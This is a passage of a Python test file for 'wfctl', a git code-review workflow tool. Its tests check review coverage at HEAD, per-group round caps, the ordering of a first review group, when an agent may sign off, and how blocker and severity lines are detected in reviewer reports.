MONEY_RULES = Group("money-rules", "code-review", tuple(Reviewer(f"m{i}", "claude", None) for i in (1, 2)))
MONEY = Group("money", "code-review", tuple(Reviewer(f"m{i}", "claude", None) for i in (1, 2)))


def test_a_relay_whose_letter_matches_two_groups_names_the_one_to_rename(state: Path) -> None:
    """A group renamed on the branch leaves the trunk's old name required, so
    both groups number their reviewers `m1`, `m2`, and picking either one
    could save a report into the wrong run (PR-025)."""
    with pytest.raises(_review.RelayRefused) as refused:
        _review.relay(
            folders_of(state), [SECURITY, MONEY_RULES, MONEY], "m2", "write denied", "text",
            trunk="main", required={"money-rules"},
        )

    assert str(refused.value) == (
        "reviewer m2 matches two groups, money-rules and money.\n"
        "  main still requires money-rules, so rename money in wfctl.json to start with a "
        "different letter."
    )


def test_a_relay_matching_two_groups_neither_required_asks_to_rename_one(state: Path) -> None:
    with pytest.raises(_review.RelayRefused, match=r"^reviewer m2 matches two groups, "
                       r"money-rules and money; rename one in wfctl.json$"):
        _review.relay(folders_of(state), [MONEY_RULES, MONEY], "m2", "write denied", "text")


# --- coverage at HEAD, shared by the guard and status --------------------------


def head_state(repo: Path) -> Path:
    """The state folder `pending_at_head` resolves for the fixture's branch,
    which is where a run or a sign-off has to land for it to count."""
    return _paths.resolve_agent_dir(repo, "637-x")


def test_coverage_at_head_lists_every_group_on_a_branch_nobody_reviewed(repo: Path) -> None:
    """Both default groups are required, so a branch with commits of its own
    and no run reads both groups pending, oldest commit first."""
    first = commit(repo, "a")
    second = commit(repo, "b")

    coverage = _review.pending_at_head(repo, "637-x")

    assert coverage.error is None
    assert coverage.pending == {"security": (first, second), "code": (first, second)}


def test_coverage_at_head_is_empty_once_every_group_has_reviewed_head(repo: Path) -> None:
    commit(repo, "a")
    state = head_state(repo)
    complete(repo, state, SECURITY)
    complete(repo, state, CODE)

    assert _review.pending_at_head(repo, "637-x").pending == {}


def test_coverage_at_head_is_empty_after_a_person_approves_head(repo: Path) -> None:
    head = commit(repo, "a")
    _review.sign_off(head_state(repo), head, BRANCH_ID)

    assert _review.pending_at_head(repo, "637-x").pending == {}


def test_coverage_at_head_counts_one_commit_made_after_a_complete_review(repo: Path) -> None:
    commit(repo, "a")
    state = head_state(repo)
    complete(repo, state, SECURITY)
    complete(repo, state, CODE)
    later = commit(repo, "b")

    assert _review.pending_at_head(repo, "637-x").pending == {
        "security": (later,), "code": (later,),
    }


def test_coverage_at_head_returns_an_error_for_a_branch_with_no_commits(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Status reads HEAD itself, and a branch with no commits has none, so the
    reading returns the error rather than crashing `wfctl status`."""
    empty = tmp_path / "empty"
    subprocess.run(["git", "init", "-q", "-b", "637-x", str(empty)], check=True)
    monkeypatch.setenv("XDG_STATE_HOME", str(tmp_path / "xdg"))

    coverage = _review.pending_at_head(empty, "637-x")

    assert coverage.error is not None
    assert coverage.pending == {}


def test_coverage_at_head_names_a_broken_trunk_config_and_the_fix(
    tmp_path: Path, repo: Path,
) -> None:
    push_to_main(tmp_path, repo, "wfctl.json", '{"review": {"groups": "x"}}\n')
    commit(repo, "a")

    coverage = _review.pending_at_head(repo, "637-x")

    assert coverage.error is not None
    assert coverage.error.startswith("can't read the review config: wfctl.json at origin/main")
    assert coverage.remedy == (
        "  Fix review in the wfctl.json the error names, then run wfctl check config."
    )


def test_coverage_at_head_names_a_broken_branch_config_with_the_same_fix(repo: Path) -> None:
    """`required_at` also reads the branch's own `wfctl.json`, so the remedy
    names whichever file the error does rather than always the trunk's."""
    head = commit(repo, "wfctl.json", '{"review": {"groups": "x"}}\n')

    coverage = _review.pending_at_head(repo, "637-x")

    assert coverage.error is not None
    assert f"wfctl.json at {head[:7]}" in coverage.error
    assert coverage.remedy == (
        "  Fix review in the wfctl.json the error names, then run wfctl check config."
    )


def test_coverage_at_head_with_no_trunk_returns_its_message_and_no_remedy(repo: Path) -> None:
    """A trunk error names its own fix, so a second remedy line would repeat it."""
    commit(repo, "a")
    git(repo, "remote", "remove", "origin")
    git(repo, "branch", "-D", "main")

    coverage = _review.pending_at_head(repo, "637-x")

    assert coverage.error is not None
    assert coverage.remedy is None


def test_coverage_at_head_returns_the_trunk_ref_it_measured_against(repo: Path) -> None:
    """The guard's record check needs the same ref, and reading the trunk a
    second time would cost the hook another set of git calls."""
    commit(repo, "a")

    assert _review.pending_at_head(repo, "637-x").trunk_ref == "refs/remotes/origin/main"


# --- coverage at HEAD, the half only status reads ------------------------------


def test_coverage_for_status_caps_a_group_that_used_its_rounds(
    tmp_path: Path, repo: Path,
) -> None:
    push_to_main(tmp_path, repo, "wfctl.json", '{"review": {"rounds": 1}}\n')
    git(repo, "merge", "-q", "--ff-only", "origin/main")
    commit(repo, "a")
    complete(repo, head_state(repo), SECURITY)
    commit(repo, "b")

    coverage = _review.pending_at_head(repo, "637-x", for_status=True)

    assert coverage.capped == ("security",)


def test_coverage_for_status_caps_the_last_allowed_round_while_it_runs(
    tmp_path: Path, repo: Path,
) -> None:
    """Found by the review panel on #679. `start` can't resume an open run, so
    a session restarted mid-panel is refused at the cap whatever status says.
    An automatic row would only send it into that refusal one command later,
    so the group reads capped while its last round runs."""
    push_to_main(tmp_path, repo, "wfctl.json", '{"review": {"rounds": 1}}\n')
    git(repo, "merge", "-q", "--ff-only", "origin/main")
    commit(repo, "a")
    started = _review.start(repo, folders_of(head_state(repo)), SECURITY, cap=1)
    assert started.run is not None

    coverage = _review.pending_at_head(repo, "637-x", for_status=True)

    assert "security" in coverage.capped
    with pytest.raises(_review.RoundCapReached):
        _review.start(repo, folders_of(head_state(repo)), SECURITY, cap=1)


def test_coverage_for_status_caps_a_last_round_that_started_before_head(
    tmp_path: Path, repo: Path,
) -> None:
    """A run started at an older commit can't cover HEAD once it completes, so
    a person still has to approve."""
    push_to_main(tmp_path, repo, "wfctl.json", '{"review": {"rounds": 1}}\n')
    git(repo, "merge", "-q", "--ff-only", "origin/main")
    commit(repo, "a")
    started = _review.start(repo, folders_of(head_state(repo)), SECURITY, cap=1)
    assert started.run is not None
    commit(repo, "b")

    coverage = _review.pending_at_head(repo, "637-x", for_status=True)

    assert "security" in coverage.capped


def test_coverage_for_status_caps_every_pending_group_at_a_cap_of_zero(
    tmp_path: Path, repo: Path,
) -> None:
    push_to_main(tmp_path, repo, "wfctl.json", '{"review": {"rounds": 0}}\n')
    git(repo, "merge", "-q", "--ff-only", "origin/main")
    commit(repo, "a")

    coverage = _review.pending_at_head(repo, "637-x", for_status=True)

    assert coverage.capped == ("security", "code")


def test_coverage_for_status_agrees_with_start_at_every_count_after_a_sign_off(
    tmp_path: Path, repo: Path,
) -> None:
    """Status and the refusal count the window through one function. If they
    counted it differently, the status screen would say a group can run while
    `review start` refuses it (SC-002)."""
    push_to_main(tmp_path, repo, "wfctl.json", '{"review": {"rounds": 3}}\n')
    git(repo, "merge", "-q", "--ff-only", "origin/main")
    agent_dir = head_state(repo)
    rounds_dir = _paths.resolve_round_dir(repo, "637-x")
    commit(repo, "a")
    for _ in range(3):
        _review.start(repo, folders_of(agent_dir), SECURITY, cap=3, rounds_dir=rounds_dir)
    signed = commit(repo, "b")
    _review.sign_off(agent_dir, signed, BRANCH_ID, _review.round_counts(agent_dir, rounds_dir))

    for step in range(4):
        commit(repo, f"after-{step}")
        capped = "security" in _review.pending_at_head(repo, "637-x", for_status=True).capped
        try:
            _review.start(repo, folders_of(agent_dir), SECURITY, cap=3, rounds_dir=rounds_dir)
            refused = False
        except _review.RoundCapReached:
            refused = True
        assert capped == refused, f"step {step}"


def test_coverage_for_status_caps_nothing_a_person_approved(tmp_path: Path, repo: Path) -> None:
    push_to_main(tmp_path, repo, "wfctl.json", '{"review": {"rounds": 0}}\n')
    git(repo, "merge", "-q", "--ff-only", "origin/main")
    head = commit(repo, "a")
    _review.sign_off(head_state(repo), head, BRANCH_ID)

    assert _review.pending_at_head(repo, "637-x", for_status=True).capped == ()


def test_coverage_for_status_lets_the_agent_sign_only_with_a_grant_and_no_earlier_sign_off(
    tmp_path: Path, repo: Path,
) -> None:
    """`review agent-sign-off` refuses with no grant behind the mode and after
    an earlier agent sign-off since the user's last one. Status read neither,
    so it pointed an unattended run at a command that refused (code review c1
    and c2 on #905, run 002)."""
    from wfctl import evidence

    push_to_main(tmp_path, repo, "wfctl.json", '{"review": {"rounds": 1}}\n')
    git(repo, "merge", "-q", "--ff-only", "origin/main")
    agent_dir = head_state(repo)
    commit(repo, "a")
    complete(repo, agent_dir, SECURITY, "637-x")
    commit(repo, "b")

    def may_sign() -> bool:
        return _review.pending_at_head(repo, "637-x", for_status=True).agent_may_sign

    assert _review.pending_at_head(repo, "637-x", for_status=True).capped == ("security",)
    assert not may_sign()
    evidence.grant_auto_approve(agent_dir, True, BRANCH_ID)
    assert may_sign()
    _review.agent_sign_off(agent_dir, commit(repo, "c"), _review.signed_off(agent_dir))
    commit(repo, "d")
    assert not may_sign()


def test_coverage_for_status_lets_the_agent_sign_with_no_blocker_in_a_last_round(
    tmp_path: Path, repo: Path,
) -> None:
    """The agent's sign-off also refuses a blocker in a group's last round, and
    a capped group never reviews the fix, so status pointed at a command that
    would refuse for good (code review c2 on #905, run 003)."""
    from wfctl import evidence

    push_to_main(tmp_path, repo, "wfctl.json", '{"review": {"rounds": 1}}\n')
    git(repo, "merge", "-q", "--ff-only", "origin/main")
    agent_dir = head_state(repo)
    evidence.grant_auto_approve(agent_dir, True, BRANCH_ID)
    commit(repo, "a")
    complete_with(repo, agent_dir, SECURITY, {"s1": "* Severity: Low"})
    commit(repo, "b")

    coverage = _review.pending_at_head(repo, "637-x", for_status=True)

    assert coverage.capped == ("security",)
    assert not coverage.agent_may_sign


def test_coverage_for_status_keeps_the_agent_from_signing_while_the_last_round_is_open(
    tmp_path: Path, repo: Path,
) -> None:
    """The agent's sign-off refuses a group whose last run hasn't completed,
    which is where a session lands if it restarts mid-panel at the cap.
    Status read the round before it and pointed at that sign-off (code review
    c1 and c2 on #905, run 004)."""
    from wfctl import evidence

    push_to_main(tmp_path, repo, "wfctl.json", '{"review": {"rounds": 1}}\n')
    git(repo, "merge", "-q", "--ff-only", "origin/main")
    agent_dir = head_state(repo)
    evidence.grant_auto_approve(agent_dir, True, BRANCH_ID)
    commit(repo, "a")
    _review.start(repo, folders_of(agent_dir), SECURITY, cap=1)

    coverage = _review.pending_at_head(repo, "637-x", for_status=True)

    assert coverage.capped == ("security",)
    assert not coverage.agent_may_sign


def test_coverage_for_status_ignores_an_open_run_in_a_group_that_owes_nothing(
    tmp_path: Path, repo: Path,
) -> None:
    """If the first group's run never completes and the user signs off on that
    group alone, its open run stays its latest for good. Status read open runs
    in every group, so it asked the user on every later commit, while the
    agent's sign-off would succeed (code review c2 on #905, run 005; the
    status half, c1 and c2 in run 006)."""
    from wfctl import evidence

    push_to_main(tmp_path, repo, "wfctl.json", json.dumps({"review": {
        "rounds": 1,
        "groups": [{"group": "rabbit", "when": "first",
                    "reviewers": [{"name": "claude", "count": 1}]}],
    }}) + "\n")
    git(repo, "merge", "-q", "--ff-only", "origin/main")
    agent_dir = head_state(repo)
    evidence.grant_auto_approve(agent_dir, True, BRANCH_ID)
    a = commit(repo, "a")
    _review.start(repo, folders_of(agent_dir), RABBIT, cap=1)
    _review.first_sign_off(agent_dir, a, "rabbit")
    b = commit(repo, "b")
    complete(repo, agent_dir, SECURITY, "637-x")
    complete(repo, agent_dir, CODE, "637-x")
    # The commands write these notes, and status recounts the rounds from them.
    _review_notes.record(repo, a, _review_notes.first_sign_off_line("rabbit"))
    _review_notes.record(repo, b, _review_notes.group_line("security"))
    _review_notes.record(repo, b, _review_notes.group_line("code"))
    commit(repo, "c")

    coverage = _review.pending_at_head(repo, "637-x", for_status=True)

    assert coverage.capped == ("security", "code")
    assert coverage.agent_may_sign


def test_coverage_for_status_answers_no_when_a_state_file_cant_be_read(
    tmp_path: Path, repo: Path,
) -> None:
    """If the user's sign-off file can't be read, wfctl can't tell whether the
    agent already signed off since it, so it asks the user instead of pointing
    at the agent's sign-off."""
    from wfctl import evidence

    agent_dir = head_state(repo)
    evidence.grant_auto_approve(agent_dir, True, BRANCH_ID)
    commit(repo, "a")
    complete(repo, agent_dir, SECURITY)
    _review.agent_sign_off(agent_dir, commit(repo, "b"), None)
    _review.sign_off_path(agent_dir).write_text("{not json")

    assert not _review.agent_may_sign(folders_of(agent_dir), [SECURITY], (), BRANCH_ID, 4)


def test_coverage_for_the_guard_reads_no_caps_and_creates_no_tally_folder(
    tmp_path: Path, repo: Path,
) -> None:
    """The guard leaves `for_status` off, so it pays for no extra trunk read and
    status's reading never writes review state."""
    push_to_main(tmp_path, repo, "wfctl.json", '{"review": {"rounds": 0}}\n')
    git(repo, "merge", "-q", "--ff-only", "origin/main")
    commit(repo, "a")
    before = sorted(p for p in (tmp_path / "xdg").rglob("*"))

    coverage = _review.pending_at_head(repo, "637-x")

    assert coverage.capped == ()
    assert coverage.since == {}
    assert sorted(p for p in (tmp_path / "xdg").rglob("*")) == before


def test_since_is_the_last_reviewed_commit_after_a_run(repo: Path) -> None:
    commit(repo, "a")
    reviewed = complete(repo, head_state(repo), SECURITY).head
    commit(repo, "b")

    since = _review.pending_at_head(repo, "637-x", for_status=True).since

    assert since == {"security": reviewed, "code": None}


def test_since_is_the_approved_commit_with_no_completed_run(repo: Path) -> None:
    signed = commit(repo, "a")
    _review.sign_off(head_state(repo), signed, BRANCH_ID)
    commit(repo, "b")

    since = _review.pending_at_head(repo, "637-x", for_status=True).since

    assert since == {"security": signed, "code": signed}


def test_since_is_an_approval_made_after_the_last_run(repo: Path) -> None:
    """The count starts after the person's approval, so the commit it names has
    to be that one too, or the line pairs a right count with the wrong commit."""
    commit(repo, "a")
    state = head_state(repo)
    complete(repo, state, SECURITY)
    signed = commit(repo, "b")
    _review.sign_off(state, signed, BRANCH_ID)
    commit(repo, "c")

    since = _review.pending_at_head(repo, "637-x", for_status=True).since

    assert since["security"] == signed


def test_since_is_the_agent_sign_off_after_a_run_and_a_person_sign_off(
    repo: Path, monkeypatch: pytest.MonkeyPatch,
) -> None:
    """With a completed run, a person's sign-off, and the agent's sign-off all
    on the branch, the label compared only the first two and named the
    person's commit, which counts the commits the agent's sign-off covers as
    unreviewed (CodeRabbit on #996)."""
    commit(repo, "a")
    state = head_state(repo)
    complete(repo, state, SECURITY)
    person = commit(repo, "b")
    _review.sign_off(state, person, BRANCH_ID)
    agent = commit(repo, "c")
    agent_signs(monkeypatch, state, agent, person)
    commit(repo, "d")

    since = _review.pending_at_head(repo, "637-x", for_status=True).since

    assert since["security"] == agent


def test_since_is_a_merge_that_descends_from_two_diverging_commits(
    repo: Path, monkeypatch: pytest.MonkeyPatch,
) -> None:
    """The last reviewed commit and the person's sign-off sit on two sides of a
    merge, and the agent signed off on the merge. The walk met the diverging
    pair first and answered `not reviewed yet`, though the merge descends
    from both (security review s1 on #905, run 018)."""
    branch = git(repo, "rev-parse", "--abbrev-ref", "HEAD").strip()
    base = git(repo, "rev-parse", "HEAD").strip()
    commit(repo, "a")
    state = head_state(repo)
    complete(repo, state, SECURITY)
    git(repo, "checkout", "-q", "-b", "side", base)
    person = commit(repo, "p")
    _review.sign_off(state, person, BRANCH_ID)
    git(repo, "checkout", "-q", branch)
    git(repo, "merge", "-q", "--no-edit", "side")
    merge = git(repo, "rev-parse", "HEAD").strip()
    agent_signs(monkeypatch, state, merge, person)
    commit(repo, "d")

    since = _review.pending_at_head(repo, "637-x", for_status=True).since

    assert since["security"] == merge


def test_since_stays_the_last_reviewed_commit_after_a_merge_from_main(
    tmp_path: Path, repo: Path,
) -> None:
    commit(repo, "a")
    reviewed = complete(repo, head_state(repo), SECURITY).head
    push_to_main(tmp_path, repo, "m")
    git(repo, "merge", "-q", "--no-edit", "origin/main")
    commit(repo, "b")

    since = _review.pending_at_head(repo, "637-x", for_status=True).since

    assert since["security"] == reviewed


def test_since_is_none_after_a_rebase_drops_the_last_reviewed_commit(
    tmp_path: Path, repo: Path,
) -> None:
    commit(repo, "a")
    complete(repo, head_state(repo), SECURITY)
    push_to_main(tmp_path, repo, "m")
    git(repo, "rebase", "-q", "origin/main")

    since = _review.pending_at_head(repo, "637-x", for_status=True).since

    assert since["security"] is None


def test_since_is_none_without_an_error_when_the_reviewed_commit_is_gone(repo: Path) -> None:
    """A last reviewed commit that `git gc` pruned is no anchor, and an unusual
    history must not block the review row."""
    commit(repo, "a")
    state = head_state(repo)
    complete(repo, state, SECURITY)
    last = state / "reviews/security/last-reviewed.json"
    data = json.loads(last.read_text())
    data["sha"] = "0" * 40
    last.write_text(json.dumps(data))
    commit(repo, "b")

    coverage = _review.pending_at_head(repo, "637-x", for_status=True)

    assert coverage.error is None
    assert coverage.since["security"] is None


# --- the first group (#945) ----------------------------------------------------


RABBIT = Group("rabbit", "code-review", (Reviewer("r1", "claude", None),), first=True)
FIRST_PANEL = [RABBIT, SECURITY, CODE]


def owed(
    repo: Path, head: str, reviewed: dict[str, str | None], signed: tuple[str, ...] = (),
) -> dict[str, tuple[str, ...]]:
    return _review.unreviewed(repo, FIRST_PANEL, head, reviewed, signed)


def test_the_first_group_owes_nothing_after_its_review_and_the_others_owe_its_fixes(
    repo: Path,
) -> None:
    """The whole point of #945: CodeRabbit reviews once, and the panel reviews
    its fixes instead of another CodeRabbit run (Scenario 1, "Must let
    through" 1)."""
    a = commit(repo, "a")
    b = commit(repo, "b")

    found = owed(repo, b, {"rabbit": a, "security": None, "code": None})

    assert found == {"security": (a, b), "code": (a, b)}


def test_a_branch_the_first_group_never_reviewed_owes_it_every_commit(repo: Path) -> None:
    """"Must keep catching" 1: the first group is still required at merge
    (FR-009)."""
    a = commit(repo, "a")
    b = commit(repo, "b")

    found = owed(repo, b, {"rabbit": None, "security": b, "code": b})

    assert found == {"rabbit": (a, b)}


def test_a_fix_after_the_first_groups_review_is_unreviewed_for_the_other_groups(
    repo: Path,
) -> None:
    """"Must keep catching" 2: the first group's review covers nothing for
    any other group."""
    a = commit(repo, "a")
    b = commit(repo, "b")

    found = owed(repo, b, {"rabbit": a, "security": a, "code": b})

    assert found == {"security": (b,)}


def test_an_ordinary_sign_off_covers_the_first_group_with_the_rest(repo: Path) -> None:
    """"Must let through" 4: an ordinary sign-off covers every group, as it
    does today."""
    commit(repo, "a")
    b = commit(repo, "b")

    assert owed(repo, b, {"rabbit": None, "security": None, "code": None}, (b,)) == {}


def test_an_ordinary_sign_off_counts_as_the_first_groups_one_review(repo: Path) -> None:
    """A later commit still needs security and code, and not the first group,
    since the sign-off stood in for its one review."""
    a = commit(repo, "a")
    b = commit(repo, "b")

    found = owed(repo, b, {"rabbit": None, "security": None, "code": None}, (a,))

    assert found == {"security": (b,), "code": (b,)}


def test_with_no_first_group_every_group_owes_every_commit_as_today(repo: Path) -> None:
    """FR-010 and "Must let through" 2."""
    a = commit(repo, "a")
    b = commit(repo, "b")

    found = _review.unreviewed(
        repo, [SECURITY, CODE], b, {"security": a, "code": None}, (),
    )

    assert found == {"security": (b,), "code": (a, b)}


def test_a_first_group_review_that_reached_the_trunk_does_not_cover_the_branch(
    repo: Path,
) -> None:
    """The state reader can return a commit that has since reached the trunk,
    and that commit is no review of this branch's own work (research R-001)."""
    a = commit(repo, "a")
    git(repo, "push", "-q", "origin", "HEAD:main")
    git(repo, "fetch", "-q", "origin")
    b = commit(repo, "b")

    found = owed(repo, b, {"rabbit": a, "security": b, "code": b})

    assert found == {"rabbit": (b,)}


def test_a_rebase_that_drops_the_first_groups_commit_makes_it_owe_the_branch_again(
    repo: Path,
) -> None:
    """R-005: the reviewed commit is no longer an ancestor of the head."""
    a = commit(repo, "a")
    git(repo, "reset", "-q", "--hard", "main")
    c = commit(repo, "a-rewritten")

    found = owed(repo, c, {"rabbit": a, "security": c, "code": c})

    assert found == {"rabbit": (c,)}


def test_start_refuses_another_group_before_the_first_group_has_reviewed(
    repo: Path, state: Path,
) -> None:
    """Scenario 1, "Must keep catching" 6. If the agent ran the first group
    after the panel, its fixes would cost the panel another round, which is
    the work running it first saves. A refused start writes nothing and
    spends no round."""
    commit(repo, "a")

    with pytest.raises(_review.FirstGroupPending) as raised:
        _review.start(repo, folders_of(state), SECURITY, cap=9, groups=FIRST_PANEL)

    assert (raised.value.first, raised.value.group) == ("rabbit", "security")
    assert not (state / "reviews" / "security").exists()


def test_start_refuses_while_the_first_groups_run_is_incomplete(
    repo: Path, state: Path,
) -> None:
    """Scenario 3: a run that hasn't completed has no last reviewed commit."""
    commit(repo, "a")
    _review.start(repo, folders_of(state), RABBIT, cap=9, groups=FIRST_PANEL)

    with pytest.raises(_review.FirstGroupPending):
        _review.start(repo, folders_of(state), SECURITY, cap=9, groups=FIRST_PANEL)


def test_start_runs_another_group_once_the_first_group_has_reviewed(
    repo: Path, state: Path,
) -> None:
    """Scenario 2, and Scenario 4: the first group can run again, which counts
    as a round ("Must let through" 3, FR-008)."""
    commit(repo, "a")
    complete(repo, state, RABBIT)
    commit(repo, "b")

    started = _review.start(repo, folders_of(state), SECURITY, cap=9, groups=FIRST_PANEL)
    again = _review.start(repo, folders_of(state), RABBIT, cap=9, groups=FIRST_PANEL)

    assert started.run is not None
    assert again.run is not None
    assert again.rounds == 1


def test_start_refuses_when_the_first_groups_review_reached_the_trunk(
    repo: Path, state: Path,
) -> None:
    """R-004: `start` asks `unreviewed`, so it carries the branch-commit
    condition the guard applies rather than a copy of the rule without it."""
    commit(repo, "a")
    complete(repo, state, RABBIT)
    git(repo, "push", "-q", "origin", "HEAD:main")
    git(repo, "fetch", "-q", "origin")
    commit(repo, "b")

    with pytest.raises(_review.FirstGroupPending):
        _review.start(repo, folders_of(state), SECURITY, cap=9, groups=FIRST_PANEL)


def test_a_capped_group_gets_the_first_group_refusal_rather_than_the_cap_one(
    repo: Path, state: Path,
) -> None:
    """The cap refusal asks the user for an ordinary sign-off, which also
    skips security and code. The first-group refusal names the sign-off that
    skips only the first group."""
    commit(repo, "a")

    with pytest.raises(_review.FirstGroupPending):
        _review.start(repo, folders_of(state), SECURITY, cap=0, groups=FIRST_PANEL)


def test_a_first_group_sign_off_releases_the_first_group_and_no_other(
    repo: Path, state: Path,
) -> None:
    """Scenario 5 and "Must let through" 5: a person signs off the first group
    alone when it can't run, and security and code still owe every commit.
    "Must keep catching" 7: it counts for no other group."""
    a = commit(repo, "a")
    b = commit(repo, "b")
    _review.first_sign_off(state, b, "rabbit")

    assert _review.coverage_from_state(state, FIRST_PANEL)[2] == (b,)
    assert pending(repo, state, FIRST_PANEL, b) == {"security": (a, b), "code": (a, b)}
    assert _review.unreviewed(repo, [SECURITY], b, {"security": None}, (), (b,)) == {
        "security": (a, b),
    }


def test_a_first_group_sign_off_naming_a_group_that_is_not_first_is_ignored(
    repo: Path, state: Path,
) -> None:
    """The state file is the agent's to write, so the reader counts it only
    for the trunk's first group, behind the command's own refusal."""
    commit(repo, "a")
    b = commit(repo, "b")
    _review.first_sign_off(state, b, "security")

    assert _review.coverage_from_state(state, FIRST_PANEL)[2] == ()


def test_a_first_group_sign_off_leaves_the_ordinary_sign_off_and_round_windows(
    repo: Path, state: Path,
) -> None:
    """FR-006a. It decides nothing about the other groups, so it opens no new
    round window for them."""
    commit(repo, "a")
    _review.start(repo, folders_of(state), RABBIT, cap=9, groups=FIRST_PANEL)
    b = commit(repo, "b")
    _review.first_sign_off(state, b, "rabbit")

    assert not _review.sign_off_path(state).exists()
    assert _review.latest_sign_off(state, BRANCH_ID) == (None, None)
    assert _review.rounds_in_window(state, "rabbit", BRANCH_ID) == 1


def test_start_runs_another_group_after_a_first_group_sign_off(
    repo: Path, state: Path,
) -> None:
    """The release the walkthrough asked for: CodeRabbit can't run, the user
    signs it off alone, and the panel goes ahead."""
    commit(repo, "a")
    b = commit(repo, "b")
    _review.first_sign_off(state, b, "rabbit")

    started = _review.start(repo, folders_of(state), SECURITY, cap=9, groups=FIRST_PANEL)

    assert started.run is not None


def test_a_leftover_first_group_sign_off_is_not_read_when_no_group_is_first(
    state: Path,
) -> None:
    """A trunk that drops `when` can leave the file behind, and the guard,
    status, and both sign-offs read coverage on every call. A broken leftover
    file would fail all of them in a repository where it decides nothing
    (CodeRabbit on #956)."""
    path = _review.first_sign_off_path(state)
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text("not json")

    assert _review.first_signed_off(state, [SECURITY, CODE]) is None


def test_a_first_group_review_at_a_clean_merge_of_main_counts_for_the_branch(
    tmp_path: Path, repo: Path,
) -> None:
    """A clean merge of `main` is left out of the range a group reviews, but
    it is still one of the branch's commits. A first group that reviewed at
    one would otherwise owe the next commit and hold back the other groups
    (CodeRabbit on #956)."""
    commit(repo, "a")
    push_to_main(tmp_path, repo, "m1")
    git(repo, "merge", "-q", "--no-edit", "origin/main")
    merge = git(repo, "rev-parse", "HEAD")
    b = commit(repo, "b")

    found = owed(repo, b, {"rabbit": merge, "security": b, "code": b})

    assert found == {}


# --- blockers in the last completed run (#905) ---------------------------------


def complete_with(
    repo: Path, state: Path, group: Group, findings: Mapping[str, str],
    verdict: str | None = None,
) -> _review.Started:
    """`complete`, with `findings[rid]` written above that reviewer's verdict.
    The verdict is `Request changes` for a reviewer with findings and
    `Approve` for one without, unless `verdict` names one for every report."""
    started = _review.start(repo, folders_of(state), group, cap=9)
    assert started.run is not None
    for r in started.expected:
        body = findings.get(r, "No findings.")
        said = verdict or ("Request changes" if r in findings else "Approve")
        started.run.new_file(f"{r}.md").write_text(
            f"Reviewed: {started.head[:7]}\n\n{body}\n\nVerdict: {said}\n"
        )
    assert _review.check(folders_of(state), group.name).complete
    return started


CUSTOM_SECURITY = Group("sec-extra", "reviewing-security", SECURITY.reviewers)
SECURITY_OWN_SKILL = Group("security", "our-security-rubric", SECURITY.reviewers)


@pytest.mark.parametrize(("group", "line"), [
    (CODE, "BLOCKER wfctl/x.py:L3 — the lock is never released"),
    (CODE, "- **BLOCKER** wfctl/x.py:L3 — it isn't released"),
    (CODE, "| BLOCKER | wfctl/x.py | it isn't released |"),
    (SECURITY, "* Severity: Medium"),
    (SECURITY_OWN_SKILL, "* Severity: Low"),
    (CUSTOM_SECURITY, "**Severity:** High"),
    (SECURITY, "- **Severity**: High"),
    (SECURITY, "| Severity | High |"),
    # Security review s1 and s2, run 003: a reviewer that writes the label
    # in another case and still approves would otherwise pass the check.
    (SECURITY, "severity: Low"),
    (SECURITY, "* SEVERITY: High"),
    # Code review c1 and c2, run 001: the same drift in the code rubric's word.
    (CODE, "Blocker: x.py:L3 — broken"),
    (CODE, "- **Blocker** x.py:L3 — broken"),
    (CODE, "1. BLOCKER x.py:L3 — broken"),
    (CODE, "[BLOCKER] x.py:L3 — broken"),
    # Code review c1, c2 and c4, run 002: a label with nothing behind it
    # still stops the run. Telling it apart from a real blocker would mean
    # reading the reviewer's prose, and a wrong guess there signs off over a
    # blocker, while this one only asks the user.
    (CODE, "Blocker: none"),
])
def test_a_blocker_in_the_last_completed_run_is_found(
    repo: Path, state: Path, group: Group, line: str,
) -> None:
    """The agent can't sign off past a finding the rubric marks as one to fix
    before merging, and any security finding counts, since the record leaves
    no security finding to the agent's judgment (`agent-signs-off-at-round-cap`).
    The group named `security` counts by name, whatever its skill, so a
    repository can't drop the rule by renaming the rubric (plan review PR-004)."""
    commit(repo, "a")
    started = complete_with(repo, state, group, {"s2" if group is not CODE else "c2": line})

    found = _review.last_run_blocker(folders_of(state), group, BRANCH_ID)

    assert found is not None
    assert (found.run, found.reviewer, found.line) == (
        started.run.number, "s2" if group is not CODE else "c2", line,
    )


@pytest.mark.parametrize(("group", "line"), [
    (CODE, "No blocker here, and a BLOCKER would be named first."),
    (CODE, "WARNING wfctl/x.py:L3 — rename this"),
    (CODE, "* Severity: High"),
    (SECURITY, "No findings."),
])
def test_prose_and_other_severities_are_not_blockers(
    repo: Path, state: Path, group: Group, line: str,
) -> None:
    """The word in prose, a lower severity, and a `Severity:` line outside a
    security group aren't blockers, or every review that mentions the word
    would stop the run."""
    commit(repo, "a")
    complete_with(repo, state, group, {f"{group.name[0]}1": line}, verdict="Approve")

    assert _review.last_run_blocker(folders_of(state), group, BRANCH_ID) is None


def test_a_security_report_asking_for_changes_is_a_blocker(repo: Path, state: Path) -> None:
    """Every counted report ends on a verdict, so a security reviewer's
    `Request changes` can't be missing the way a `Severity` line in an
    unexpected format can. Read alone, the line patterns let a finding in a
    shape they miss through (security review s2 on #905)."""
    commit(repo, "a")
    started = complete_with(repo, state, SECURITY, {"s2": "A finding, in prose."})

    found = _review.last_run_blocker(folders_of(state), SECURITY, BRANCH_ID)

    assert found is not None
    assert (found.run, found.reviewer, found.line) == (
        started.run.number, "s2", "Verdict: Request changes",
    )


@pytest.mark.parametrize("ending", [
    "## Verdict\n\nRequest changes",
    "Verdict (security): Request changes",
    "**Verdict:** _Request changes_",
])
def test_every_verdict_form_judge_counts_is_read_as_a_change_request(
    repo: Path, state: Path, ending: str,
) -> None:
    """A report counts toward the run when `judge` finds its verdict, so the
    blocker check has to read the verdict the same way. Otherwise a split or
    labelled verdict counts and its change request is missed (security
    review s1 and s2, round 2, on #905)."""
    commit(repo, "a")
    started = _review.start(repo, folders_of(state), SECURITY, cap=9)
    assert started.run is not None
    for r in started.expected:
        body = f"A finding, in prose.\n\n{ending}" if r == "s1" else "No findings.\n\nVerdict: Approve"
        started.run.new_file(f"{r}.md").write_text(f"Reviewed: {started.head[:7]}\n\n{body}\n")
    assert _review.check(folders_of(state), "security").complete

    found = _review.last_run_blocker(folders_of(state), SECURITY, BRANCH_ID)

    assert found is not None and found.reviewer == "s1"


def test_a_code_report_asking_for_changes_is_not_a_blocker(repo: Path, state: Path) -> None:
